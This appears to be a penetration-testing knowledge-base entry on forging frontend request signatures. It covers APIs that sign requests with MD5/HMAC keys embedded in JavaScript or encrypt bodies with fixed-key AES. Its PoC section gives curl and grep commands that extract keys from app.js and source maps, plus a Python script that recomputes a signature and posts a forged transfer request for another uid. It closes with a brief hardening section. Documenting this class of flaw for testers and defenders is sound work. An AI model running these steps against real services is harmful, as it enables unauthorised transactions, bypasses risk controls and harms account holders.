---
title: Frontend signing / reversible encryption (forging requests to bypass risk control)
cve: none (implementation flaw)
severity: high
cvss: 8.1
product: H5 / App in-house API (custom sign, AES request body)
versions: any
ports: 80, 443
keywords: sign, hmac, aes, frontend encryption, reversible, nonce, timestamp, risk control
entry: copy the algorithm and key out of app.js, recompute the sign
verified: false
sources: compiled from public material (implementation flaw class, no CVE)
---

## Fingerprint

- Request headers carry `X-Sign`, `X-Timestamp`, `X-Nonce`, `X-Device`; the body is `data=<base64>` or AES ciphertext.
- The frontend bundle contains `md5(secret + ...)`, `CryptoJS.AES.encrypt`, hardcoded `key`/`iv`.

## Preconditions

- Have an account; able to obtain the frontend JS (H5 downloads directly, App unpacking or via `.map`).
- One thing to be clear about: **the concatenation order and the fields involved follow the on-site JS**, do not copy this entry's example. Three common forms:

```
3 segments:  md5(body + ts + secret)
4 segments:  md5(body + ts + nonce + secret)
signature header: HMAC-SHA256(secret, `${ts}\n${nonce}\n${body}`) → header
```

## PoC

```bash
# 1) Grab the algorithm and key
curl -s https://target/static/js/app.js | grep -Eo '(AES|HmacSHA256|md5)\([^)]{0,80}' | head
curl -s https://target/static/js/app.js.map -o app.js.map   # if present, source can be recovered

# 2) Negative control first: replace the computed sign with deadbeef (or flip the last character), confirm the server rejects it
#    If "a wrong signature also passes" ⇒ the conclusion is not "the signature can be forged" but "there is no signature verification at all" (more severe, file a separate conclusion)

# 3) Recompute the signature and replay privileged parameters (example uses 4 segments; follow the on-site reality)
python3 - <<'PY'
import hashlib,time,requests
secret='<key copied from the js>'
ts=str(int(time.time()*1000)); nonce='abc123'
body='{"uid":10001,"action":"transfer","amount":1}'
sign=hashlib.md5((body+ts+nonce+secret).encode()).hexdigest()
r=requests.post('https://target/api/x',data=body,headers={
  'X-Sign':sign,'X-Timestamp':ts,'X-Nonce':nonce,'Content-Type':'application/json'})
print(r.status_code, r.text[:200])
PY
```

## Exploitation steps

1. Locate the signing function and the parameter order (the concatenation order of constants, timestamp, nonce, body, and whether URL encoding / JSON compaction is applied).
2. Negative control: a wrong signature should be rejected (401/403) → this shows verification really exists; then recompute a **legitimate** request and confirm the server accepts it (200 and the business operation succeeds).
3. Using the same algorithm, change `uid`/`amount`/`room`; the server accepts a request with "a correct signature but a subject that is not me" ⇒ the signature is not a security boundary (combine with `api-idor-bola.md` to amplify).
4. If the ciphertext is reversible (AES fixed key/iv, ECB), decrypt it to see what the fields mean, then construct arbitrary plaintext.
5. Verdict: only when **correct signature + privileged result** both hold does it count as "forgeable"; merely "being able to recompute" without privilege escalation is only a reverse-engineering finding, not a vulnerability.

## Fix and mitigation (hardening)

- Critical logic on the server; the frontend is display-only and not a trust boundary.
- If signing is mandatory: the server issues a short-lived token + HMAC + nonce for anti-replay (server stores nonce with TTL).
- Sensitive fields are re-validated server-side (amount, uid taken from the session); risk control is based on server-side facts rather than client claims.

## References

- OWASP Mobile Top 10 M7 (code quality / reverse engineering); OWASP A04 Insecure Design.
